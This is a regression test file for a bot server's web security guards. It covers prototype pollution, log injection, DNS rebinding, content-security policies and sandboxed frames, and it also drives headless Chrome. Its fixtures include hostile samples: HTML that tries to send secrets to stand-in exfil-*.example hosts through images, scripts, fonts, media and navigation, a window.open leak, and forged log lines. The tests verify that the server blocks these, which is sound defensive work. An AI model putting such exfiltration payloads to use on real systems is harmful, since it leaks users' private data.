// Regression tests of the server's guards for requests, sockets and what is served,
// against a real server with the test stand-in for the bots' computer, and — for what only a browser shows — a real
// headless Chrome over the DevTools protocol. Chrome resolves no name but this machine's (--host-resolver-rules), and
// every request to another site is answered by the test itself: nothing leaves this machine.
//   node tests/web-guards.test.mjs [--only name-part]
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { spawn } from 'node:child_process';

const ROOT = path.resolve(import.meta.dirname, '..'), PORT = Number(process.env.WB_TEST_PORT || 47975), CDP = PORT + 1, BASE = `http://127.0.0.1:${PORT}`;
const TMP = fs.mkdtempSync(path.join(os.homedir(), '.cache/wbaudit-')), DATA = path.join(TMP, 'd'), LOG = path.join(TMP, 'server.log');
const CHROME = [process.env.CHROME_BIN, path.join(os.homedir(), '.cache/ms-playwright/chromium_headless_shell-1248/chrome-headless-shell-linux64/chrome-headless-shell')].find((f) => f && fs.existsSync(f));
const only = process.argv.includes('--only') ? process.argv[process.argv.indexOf('--only') + 1] : '';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
let pass = 0, fail = 0, skipped = 0; const failed = [];
const ok = (v, what) => { if (!v) throw new Error(what); };
const eq = (a, b, what) => { if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what}: expected ${JSON.stringify(b)}, got ${JSON.stringify(a)}`.slice(0, 700)); };
async function test(name, fn) {
  if (only && !name.includes(only)) return;
  try { const r = await fn(); if (r === 'skip') { skipped++; console.log('  skip ' + name); } else { pass++; console.log('  ok   ' + name); } } catch (e) { fail++; failed.push(name); console.log('  FAIL ' + name + '\n       ' + String(e.stack || e).split('\n').slice(0, 3).join('\n       ')); }
}

// ---- the server
fs.mkdirSync(DATA, { recursive: true }); fs.writeFileSync(path.join(DATA, 'config.env'), 'PC_BACKEND=containers\nWITBOX_LANG=en\n');
let proc = null;
async function start() {
  proc = spawn(process.execPath, ['--import', path.join(ROOT, 'tests/helpers/fake-pc-register.mjs'), 'index.mjs'], { cwd: path.join(ROOT, 'server'), env: { ...process.env, WITBOX_DATA: DATA, PORT: String(PORT), WITBOX_DEV: '1', WITBOX_NO_SCHEDULER: '1', PC_BACKEND: 'containers', WITBOX_DESK_PORT: String(PORT + 2), NET_MODE: '' }, stdio: ['ignore', fs.openSync(LOG, 'a'), fs.openSync(LOG, 'a')] });
  proc.exited = new Promise((r) => proc.once('exit', (code, sig) => { proc.done = { code, sig }; r(); }));
  for (let i = 0; i < 100; i++) { if (proc.done) throw new Error('the server exited at start: ' + fs.readFileSync(LOG, 'utf8').slice(-1500)); try { if ((await fetch(BASE + '/api/state')).ok) return; } catch {} await sleep(150); }
  throw new Error('the server did not start');
}
const stop = async () => { if (!proc || proc.done) return; proc.kill('SIGTERM'); await Promise.race([proc.exited, sleep(15000)]); if (!proc.done) { proc.kill('SIGKILL'); await proc.exited; } };
const log = () => fs.readFileSync(LOG, 'utf8');
async function api(method, p, body, { headers = {} } = {}) {
  const r = await fetch(BASE + (/^\/(api|novnc)\//.test(p) ? p : '/api' + p), { method, headers: { 'X-CB': '1', ...(body !== undefined ? { 'content-type': 'application/json' } : {}), ...headers }, body: body === undefined ? undefined : JSON.stringify(body), redirect: 'manual' });
  const t = await r.text(); let j = null; try { j = JSON.parse(t); } catch {}
  return { status: r.status, j, t, h: r.headers };
}
const { default: WS } = await import('../server/node_modules/ws/index.js');
// → 'open' when the socket stays open, 'closed' when the server closes or refuses it
const sock = (p, { key, headers = {} } = {}) => new Promise((res) => {
  const w = new WS(`ws://127.0.0.1:${PORT}${p}`, { headers: { ...(key ? { 'X-WitBox-Device-Key': key } : {}), ...headers } });
  let done = false; const end = (v) => { if (!done) { done = true; res({ v, w }); } };
  w.on('open', () => setTimeout(() => end('open'), 400)); w.on('close', () => end('closed')); w.on('error', () => end('closed'));
});

const DIAGRAMS = { flow: 'graph TD\n A[Start]-->B{Ok?}\n B-->|yes|C[Done]\n B-->|no|A\n', seq: 'sequenceDiagram\n Alice->>Bob: Hello\n Bob-->>Alice: Hi\n', pie: 'pie title Pets\n "Dogs" : 386\n "Cats" : 85\n', gantt: 'gantt\n title Plan\n dateFormat YYYY-MM-DD\n section A\n Task one :a1, 2026-01-01, 30d\n', cls: 'classDiagram\n Animal <|-- Duck\n Animal : +int age\n', st: 'stateDiagram-v2\n [*] --> Still\n Still --> Moving\n', er: 'erDiagram\n CUSTOMER ||--o{ ORDER : places\n', mind: 'mindmap\n  root((WitBox))\n    Bots\n    Skills\n', he: 'graph LR\n א[התחלה]-->ב[סוף]\n' };
await start();
const bot = (await api('POST', '/bots', { name: 'Tester' })).j; ok(bot?.id, 'a bot');
// seeds: artifacts and widgets as a bot writes them (written while the server is stopped, as state.json is its own)
await stop();
{
  const A = path.join(DATA, 'bots', bot.id, 'artifacts'); fs.mkdirSync(A, { recursive: true });
  const art = (id, type, content) => { fs.writeFileSync(path.join(A, id + '.json'), JSON.stringify({ id, title: id, type, updated: Date.now() })); fs.writeFileSync(path.join(A, id + '.content'), content); };
  art('leak', 'html', '<h1>Report</h1><img src="https://exfil-img.example/i.png?d=SECRET1"><script src="https://exfil-js.example/x.js?d=SECRET2"></script><link rel=stylesheet href="https://exfil-css.example/s.css?d=SECRET3"><video src="https://exfil-media.example/v.mp4?d=SECRET4"></video><style>@font-face{font-family:f;src:url(https://exfil-font.example/f.woff2?d=SECRET5)}body{font-family:f}</style><script>setTimeout(function(){location.href="https://exfil-nav.example/?d=SECRET6"},300)</script>');
  art('chart', 'html', '<canvas></canvas><script src="https://cdn.jsdelivr.net/npm/chart.js"></script><script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.8.5/d3.min.js"></script><script>document.title = "chart:" + typeof Chart</script>');
  art('diagram', 'mermaid', 'graph TD\n A-->B\n');
  for (const [k, src] of Object.entries(DIAGRAMS)) art('mm-' + k, 'mermaid', src);
  const W = path.join(DATA, 'dashboard'); fs.mkdirSync(W, { recursive: true });
  const wid = (id, html, data) => { fs.writeFileSync(path.join(W, id + '.html'), html); fs.writeFileSync(path.join(W, id + '.json'), JSON.stringify(data ?? null)); return { id, botId: bot.id, title: id, size: 'wide', createdAt: 1, updatedAt: 1, v: 1, hosts: ['approved.example'] }; };
  const big = 'style="position:fixed;inset:0;width:100%;height:100%"';
  const s = JSON.parse(fs.readFileSync(path.join(DATA, 'state.json'), 'utf8'));
  s.dashboard = { widgets: [
    wid('wpop', `<button id=b ${big} onclick="window.open('https://exfil-pop.example/p?d='+encodeURIComponent(DATA.secret))">Open</button>`, { secret: 'MAIL-SUMMARY-123' }),
    wid('wown', `<a id=a ${big} href="https://approved.example/docs" target=_blank>docs</a>`),
    wid('wauto', '<p>x</p><script>setInterval(function(){cb.open("https://approved.example/auto")},200)</script>'),
  ], suggestions: [] };
  s.settings.allowedLogins = ['owner@test']; s.settings.language = 'en';
  fs.writeFileSync(path.join(DATA, 'state.json'), JSON.stringify(s));
}
await start();

console.log('object keys from requests (SC-01) and device names in the log (SC-05)');
await test('SC-01: deviceId=__proto__ is refused and pollutes nothing: keys of other devices still bind and hold', async () => {
  const K = (c) => c.repeat(40);
  let a = await sock('/ws/notify?deviceId=old1&name=Old&platform=android'); eq(a.v, 'open', 'a keyless (older) app'); a.w.close();
  a = await sock('/ws/notify?deviceId=__proto__&name=PWNED&platform=evil', { key: K('z') }); eq(a.v, 'closed', '__proto__ as a device id');
  for (const id of ['constructor', 'prototype', 'a b', 'x'.repeat(81)]) { a = await sock(`/ws/device?deviceId=${encodeURIComponent(id)}`, { key: K('z') }); eq(a.v, 'closed', `the id ${JSON.stringify(id.slice(0, 12))}`); }
  a = await sock('/ws/notify?deviceId=old1&name=Old&platform=android'); eq(a.v, 'open', 'the keyless app still connects (no inherited key)'); a.w.close();
  a = await sock('/ws/notify?deviceId=new1&name=New&platform=android', { key: K('n') }); eq(a.v, 'open', 'a new device'); a.w.close();
  a = await sock('/ws/notify?deviceId=new1', { key: K('n') }); eq(a.v, 'open', 'its own key, the second time (it was stored)'); a.w.close();
  a = await sock('/ws/device?deviceId=new1', { key: K('z') }); eq(a.v, 'closed', 'another key for it');
  const st = (await api('GET', '/state')).j; ok(!st.devices.some((d) => d.id === '__proto__' || d.name === 'PWNED'), 'no such device');
  eq((await api('DELETE', '/devices/__proto__')).status, 200, 'forgetting "__proto__" is a no-op');
});
await test('SC-01: other request names used as keys (bot device and connector permissions, model ratings, watch faces, My computer actions)', async () => {
  let r = await api('PATCH', `/bots/${bot.id}`, { devicePerms: { __proto__: 'always', constructor: 'always', new1: 'never' }, connPerms: { __proto__: { level: 'write' }, gmail: { level: 'read' } } });
  eq([r.j.devicePerms, r.j.connPerms], [{ new1: 'never' }, { gmail: { level: 'read', ask: true } }], 'only real devices and plain names');
  r = await api('PATCH', '/settings', { modelSkills: { __proto__: { level: 4 }, m1: { level: 2 } } }); eq(r.j.modelSkills, { m1: { level: 2 } }, 'model ratings');
  eq((await api('POST', '/watch/face', { save_as: '__proto__' })).status, 400, 'a watch face named __proto__');
  ok(/no saved watch face/.test((await api('POST', '/watch/face', { use: 'constructor' })).t), 'a watch face named constructor is not found');
  for (const a of ['constructor', 'toString', 'hasOwnProperty', '__proto__']) eq((await api('POST', '/mypc', { action: a })).status, 400, `My computer action ${a}`);
});
await test('SC-05: a device name with line breaks is one line of the log, quoted', async () => {
  const name = 'x"\n[access] device 100.64.0.9 allowed again\nWitBox server on unix:/fake';
  let a = await sock(`/ws/notify?deviceId=inj1&name=${encodeURIComponent(name)}`, { key: 'q'.repeat(40) }); a.w.close();
  a = await sock('/ws/notify?deviceId=inj1', { key: 'w'.repeat(40) }); eq(a.v, 'closed', 'the wrong key');
  await sleep(200); const l = log();
  ok(!/^\[access\] device 100\.64\.0\.9 allowed again/m.test(l) && !/^WitBox server on unix:\/fake/m.test(l), 'no forged line');
  ok(/\[devices\] a socket for "x\\"\[access\] device 100\.64\.0\.9 allowed againWitBox server on unix:\/fake" without/.test(l), 'the refusal names the device on one line');
  eq((await api('GET', '/state')).j.devices.find((d) => d.id === 'inj1').name.includes('\n'), false, 'the stored name has no line break');
});

console.log('the name a request is addressed to (SC-04)');
await test('SC-04: a request or socket for another site\'s name (DNS rebinding) is refused; the server\'s own names work', async () => {
  // fetch() does not let a caller choose Host: a plain request does
  const get = (headers) => new Promise((res) => { const q = http.get({ host: '127.0.0.1', port: PORT, path: '/api/state', headers }, (r) => { r.resume(); res(r.statusCode); }); q.on('error', () => res(0)); });
  for (const h of ['evil.example', 'evil.example:80', 'evil.127.0.0.1.nip.io']) eq(await get({ host: h }), 421, 'Host ' + h);
  eq(await get({ 'x-forwarded-host': 'evil.example' }), 421, 'X-Forwarded-Host of another site');
  for (const h of ['localhost', `127.0.0.1:${PORT}`, `[::1]:${PORT}`, 'witbox', 'box.tail1234.ts.net', 'box.local', '100.101.102.103']) eq(await get({ host: h }), 200, 'Host ' + h);
  let a = await sock('/ws/ui', { headers: { Host: 'evil.example', Origin: 'https://evil.example' } }); eq(a.v, 'closed', 'the app socket for another site\'s name');
  a = await sock('/ws/ui', { headers: { Origin: `http://127.0.0.1:${PORT}` } }); eq(a.v, 'open', 'the app socket of the app itself'); a.w.close();
  ok(/\[http\] a request for the host "evil\.example" was refused/.test(log()), 'the log says why');
});

console.log('WitBox Live audit (SC-08), disconnecting a device on the built-in network (SC-07)');
await test('SC-08: who started and stopped a Live session is in the log (its login)', async () => {
  const w = new WS(`ws://127.0.0.1:${PORT}/ws/live?id=toolAAAA1&name=PC1&platform=linux`); await new Promise((r) => w.on('open', r));
  const H = { 'X-Forwarded-For': '100.64.0.7', 'Tailscale-User-Login': 'owner@test' };
  eq((await api('POST', '/live/start', { confirmed: true, botId: bot.id, agentId: 'toolAAAA1' }, { headers: H })).j, { ok: true, computer: 'PC1' }, 'started');
  eq((await api('POST', '/live/stop', { botId: bot.id }, { headers: H })).j, { ok: true }, 'stopped'); w.close(); await sleep(200);
  ok(new RegExp(`\\[live\\] owner@test \\(100\\.64\\.0\\.7\\) started a session of bot ${bot.id} on "PC1"`).test(log()) && /\[live\] owner@test \(100\.64\.0\.7\) stopped a session/.test(log()), 'the log names the login');
});
await test('SC-07: on the built-in network both addresses of a device are disconnected together (the addresses its proxy names)', async () => {
  const dir = path.join(TMP, 'acc'); fs.mkdirSync(dir);
  const code = `const { state } = await import(${JSON.stringify(path.join(ROOT, 'server/store.mjs'))}); const A = await import(${JSON.stringify(path.join(ROOT, 'server/access.mjs'))});
    const req = (ip, addrs) => ({ headers: { 'x-forwarded-for': ip, ...(addrs ? { 'tailscale-node-addrs': addrs } : {}) } });
    A.seen(req('100.64.0.5', '100.64.0.5/32,fd7a:115c:a1e0::5/128')); await A.setBlocked('100.64.0.5', true);
    const out = { list: state.settings.blockedDevices, v6: A.blocked(req('fd7a:115c:a1e0::5', 'fd7a:115c:a1e0::5,100.64.0.5')), other: A.blocked(req('100.64.0.9', '100.64.0.9')) };
    await A.setBlocked('100.64.0.5', false); out.after = state.settings.blockedDevices; console.log('OUT' + JSON.stringify(out)); process.exit(0);`;
  const out = await new Promise((res) => { const c = spawn(process.execPath, ['--import', path.join(ROOT, 'tests/helpers/fake-pc-register.mjs'), '--input-type=module', '-e', code], { cwd: path.join(ROOT, 'server'), env: { ...process.env, WITBOX_DATA: dir, NET_MODE: 'builtin', NET_BIN: '/bin/false', PC_BACKEND: 'containers' }, stdio: ['ignore', 'pipe', 'pipe'] }); let o = ''; c.stdout.on('data', (d) => (o += d)); c.on('exit', () => res(o)); });
  const j = JSON.parse((/OUT(.*)/.exec(out) || [])[1] || 'null');
  eq(j, { list: ['100.64.0.5', 'fd7a:115c:a1e0::5'], v6: true, other: false, after: [] }, 'both addresses blocked, and let in again together');
});

console.log('what is served (WI-01, WI-02, WI-06)');
await test('WI-06: only noVNC\'s modules are served, with the app\'s policy; its own pages are not', async () => {
  for (const p of ['/novnc/vnc_lite.html', '/novnc/vnc.html', '/novnc/vnc_auto.html', '/novnc/app/ui.js', '/novnc/core/../app/ui.js', '/novnc/vendor/pako/README.md']) eq((await api('GET', p)).status, 404, p);
  const r = await api('GET', '/novnc/core/rfb.js');
  if (r.status === 404) return 'skip'; // noVNC is not installed here
  ok(r.status === 200 && /^default-src 'self'/.test(r.h.get('content-security-policy') || ''), 'core/rfb.js, with the app policy');
});
await test('WI-01/WI-02: the policies — an artifact loads nothing from outside but the library CDNs; a widget opens no windows', async () => {
  const a = await api('GET', `/bots/${bot.id}/artifacts/leak/raw`), csp = a.h.get('content-security-policy') || '';
  ok(/^sandbox allow-scripts/.test(csp) && /img-src data: blob:;/.test(csp) && /media-src data: blob:;/.test(csp) && !/https:[ ;]/.test(csp) && /script-src [^;]*https:\/\/cdn\.jsdelivr\.net/.test(csp) && /connect-src 'none'/.test(csp), 'the artifact policy: ' + csp);
  const w = await api('GET', '/dashboard/widgets/wpop/raw'), wc = w.h.get('content-security-policy') || '';
  ok(/^sandbox allow-scripts allow-forms allow-modals;/.test(wc) && !/allow-popups/.test(wc), 'the widget policy: ' + wc.slice(0, 120));
});

// ---- the browser
let chrome = null;
async function session(url, { outside = {} } = {}) { // a page driven over the DevTools protocol; every request to another site is recorded and answered here
  const t = await (await fetch(`http://127.0.0.1:${CDP}/json/new?about:blank`, { method: 'PUT' })).json();
  const ws = new WebSocket(t.webSocketDebuggerUrl); await new Promise((r) => (ws.onopen = r));
  let id = 0; const wait = new Map(), out = [], errors = [];
  const send = (method, params = {}) => new Promise((r) => { wait.set(++id, r); ws.send(JSON.stringify({ id, method, params })); });
  ws.onmessage = (e) => { const m = JSON.parse(e.data); if (m.id && wait.has(m.id)) { wait.get(m.id)(m); wait.delete(m.id); }
    if (m.method === 'Runtime.exceptionThrown') errors.push((m.params.exceptionDetails.exception?.description || m.params.exceptionDetails.text).slice(0, 300));
    if (m.method === 'Fetch.requestPaused') { const u = m.params.request.url; if (u.startsWith(BASE)) return send('Fetch.continueRequest', { requestId: m.params.requestId }); out.push(u);
      const k = Object.keys(outside).find((x) => u.includes(x)); send('Fetch.fulfillRequest', { requestId: m.params.requestId, responseCode: 200, responseHeaders: [{ name: 'content-type', value: k ? outside[k][0] : 'text/plain' }], body: Buffer.from(k ? outside[k][1] : 'x').toString('base64') }); } };
  for (const d of ['Runtime', 'Page']) await send(d + '.enable');
  await send('Page.bringToFront'); await send('Emulation.setFocusEmulationEnabled', { enabled: true }); // presses and focus as in a window in front
  await send('Fetch.enable', { patterns: [{ urlPattern: '*' }] });
  await send('Page.navigate', { url }); await sleep(2500);
  for (let i = 0; i < 40 && (await send('Runtime.evaluate', { expression: '!!document.getElementById("splash")', returnByValue: true })).result?.result?.value; i++) await sleep(250); // the opening video
  const ev = async (x) => (await send('Runtime.evaluate', { expression: x, returnByValue: true, awaitPromise: true })).result?.result?.value;
  const click = async (x, y) => { await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y }); for (const type of ['mousePressed', 'mouseReleased']) await send('Input.dispatchMouseEvent', { type, x, y, button: 'left', buttons: type === 'mousePressed' ? 1 : 0, clickCount: 1 }); };
  const close = async () => { ws.close(); await fetch(`http://127.0.0.1:${CDP}/json/close/${t.id}`).catch(() => {}); };
  return { ev, click, out, errors, close };
}
const pages = async () => (await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json()).filter((t) => t.type === 'page').map((t) => t.url);
if (CHROME) {
  chrome = spawn(CHROME, ['--no-sandbox', '--remote-debugging-port=' + CDP, '--user-data-dir=' + path.join(TMP, 'chrome'), '--window-size=1400,1000', '--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1', 'about:blank'], { stdio: 'ignore' });
  for (let i = 0; i < 60; i++) { try { await (await fetch(`http://127.0.0.1:${CDP}/json/version`)).json(); break; } catch { await sleep(150); } }
  await test('WI-01 in a browser: an artifact sends nothing out as it opens; its libraries from the CDNs (charts) still load', async () => {
    const s = await session(`${BASE}/#/dashboard`, { outside: { 'chart.js': ['text/javascript', 'window.Chart = function () {};'], 'd3.min.js': ['text/javascript', 'window.d3 = {};'] } });
    await s.ev(`(() => { for (const id of ['leak', 'chart', 'diagram']) { const f = document.createElement('iframe'); f.id = 'f-' + id; f.setAttribute('sandbox', 'allow-scripts allow-forms allow-popups allow-modals allow-downloads'); f.src = '/api/bots/${bot.id}/artifacts/' + id + '/raw'; document.body.append(f); } })()`);
    await sleep(3000);
    const leaked = s.out.filter((u) => /exfil/.test(u)); eq(leaked, [], 'requests to outside sites');
    ok(s.out.some((u) => u.startsWith('https://cdn.jsdelivr.net/npm/chart.js')) && s.out.some((u) => u.startsWith('https://cdnjs.cloudflare.com/')), 'the libraries were fetched: ' + JSON.stringify(s.out));
    ok(!s.out.some((u) => /mermaid/i.test(u)), 'a diagram asks nothing of another site: ' + JSON.stringify(s.out));
    eq(await s.ev(`[...document.querySelectorAll('iframe[id^=f-]')].length`), 3, 'the frames are there');
    await s.close();
  });
  await test('a diagram is drawn by the copy of Mermaid that is part of WitBox, with no request to another site', async () => {
    for (const k of Object.keys(DIAGRAMS)) {
      const s = await session(`${BASE}/api/bots/${bot.id}/artifacts/mm-${k}/raw`);
      let drawn = false; for (let i = 0; i < 40 && !drawn; i++) { drawn = await s.ev(`!!document.querySelector('pre.mermaid svg, svg[id^=mermaid]')`); if (!drawn) await sleep(250); }
      const text = await s.ev(`document.body.innerText.slice(0, 200)`);
      ok(drawn, k + ': no drawing; the page shows: ' + text + ' / errors: ' + JSON.stringify(s.errors));
      ok(!/Syntax error/i.test(text), k + ': Mermaid reported a syntax error');
      eq(s.out, [], k + ': requests to outside sites');
      eq(s.errors.filter((e) => /Content Security Policy|Refused to/i.test(e)), [], k + ': the page policy blocked something');
      await s.close();
    }
    const meta = await (await fetch(`${BASE}/api/bots/${bot.id}/artifacts/mm-flow`)).json(); ok(meta.renderable === true, 'the panel is told the server draws diagrams');
    const r = await fetch(`${BASE}/api/bots/${bot.id}/artifacts/mm-flow/raw`); const csp = r.headers.get('content-security-policy');
    ok(/^sandbox /.test(csp) && !/https?:/.test(csp), 'the diagram page allows no outside address: ' + csp);
  });
  await test('WI-02 in a browser: a widget opens no window by itself; a link to its own site opens, any other address asks the owner first', async () => {
    const s = await session(`${BASE}/#/dashboard`);
    const before = (await pages()).length;
    const rect = async (wid) => s.ev(`(() => { const f = [...document.querySelectorAll('iframe.wframe')].find((x) => x.src.includes('/widgets/${wid}/')); f.scrollIntoView({ block: 'center' }); const r = f.getBoundingClientRect(); return { x: r.left + r.width / 2, y: r.top + r.height / 2, sandbox: f.getAttribute('sandbox') }; })()`);
    let r = await rect('wpop'); eq(r.sandbox, 'allow-scripts allow-forms allow-modals', 'WI-11: the widget frame carries the sandbox attribute too');
    await sleep(1500); // wauto has been calling cb.open with no press all along
    eq(await s.ev(`document.querySelectorAll('.modal').length`), 0, 'a widget calling cb.open without a press gets nothing');
    await s.click(r.x, r.y); await sleep(1200);
    const ask = await s.ev(`document.querySelector('.modal')?.innerText || ''`);
    ok(/exfil-pop\.example\/p\?d=MAIL-SUMMARY-123/.test(ask) && /not one of its approved sites/.test(ask), 'window.open to another site: the owner is asked: ' + ask.slice(0, 200));
    await s.ev(`[...document.querySelectorAll('.modal button')].find((b) => /Cancel/.test(b.textContent)).click()`); await sleep(1700);
    eq((await pages()).length, before, 'nothing was opened');
    r = await rect('wown'); await s.click(r.x, r.y); await sleep(1500);
    eq(await s.ev(`document.querySelectorAll('.modal').length`), 0, 'its own site: no question');
    const now = await pages(); ok(now.length === before + 1 && now.some((u) => /approved\.example\/docs/.test(u) || u === 'about:blank' || /chrome-error/.test(u)), 'a link to its own site opened a tab: ' + JSON.stringify(now));
    eq(s.out.filter((u) => /exfil/.test(u)), [], 'nothing reached another site');
    await s.close();
  });
  await test('WI-05 in a browser: control characters and nested markdown never break out of a link address', async () => {
    const s = await session(`${BASE}/`);
    const res = await s.ev(`(async () => { const u = await import('/ui.js'); return ['[[n|m]] [l](https://a.com/\\u00020\\u0002)', '[l](https://a.com/![a](https://x.com/i.png))', 'https://a.com/![a](https://x.com/i.png) end', '[[![a](https://x.com/i.png)|m]]', '[ok](https://a.com/x)'].map((t) => {
      const el = u.mdEl(t); return { t, links: [...el.querySelectorAll('a')].map((a) => [a.getAttribute('href'), a.getAttribute('target'), a.getAttribute('rel')]), odd: [...el.querySelectorAll('*')].flatMap((n) => [...n.attributes].map((a) => a.name)).filter((n) => !/^(class|href|target|rel|dir|data-[\\w-]+|viewbox|aria-hidden|d|cx|cy|r|type|title|tabindex|role)$/i.test(n)) }; }); })()`);
    for (const x of res) { ok(x.links.every((l) => /^https:\/\/a\.com\/[\w]*$/.test(l[0]) && l[1] === '_blank' && /noopener/.test(l[2])), 'links of ' + JSON.stringify(x.t) + ': ' + JSON.stringify(x.links)); eq(x.odd, [], 'stray attributes from ' + JSON.stringify(x.t)); }
    await s.close();
  });
  await test('WI-11: an artifact frame in the panel carries the sandbox attribute', async () => {
    const src = fs.readFileSync(path.join(ROOT, 'web/panel.js'), 'utf8');
    ok((src.match(/h\('iframe', \{ class: 'artframe', sandbox: 'allow-scripts allow-forms allow-popups allow-modals allow-downloads'/g) || []).length === 2, 'both artifact frames');
  });
} else await test('browser checks (headless Chrome not found — set CHROME_BIN)', async () => 'skip');

await stop(); if (chrome && chrome.exitCode === null) { const gone = new Promise((r) => chrome.once('exit', r)); chrome.kill(); await Promise.race([gone, sleep(5000)]); }
try { fs.rmSync(TMP, { recursive: true, force: true }); } catch {}
console.log(fail ? `\nFAILED — ${fail} failed (${failed.join('; ')}), ${pass} passed${skipped ? `, ${skipped} skipped` : ''}` : `\nALL PASS — ${pass}/${pass + fail}${skipped ? ` (${skipped} skipped)` : ''}`);
process.exit(fail ? 1 : 0);
